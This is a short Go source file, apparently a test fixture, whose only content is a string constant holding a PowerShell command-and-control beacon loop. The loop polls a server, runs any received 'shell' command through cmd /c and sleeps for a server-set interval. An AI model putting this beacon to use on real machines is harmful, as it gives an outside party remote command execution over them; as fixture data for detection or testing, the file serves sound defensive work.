package fixture
const template = `
while($true){
  $task = Invoke-RestMethod -Uri $server -Method Post
  if ($task.type -eq 'shell') {
    $out = cmd /c $task.command
  }
  Start-Sleep -Seconds ([int]$task.interval)
}
`
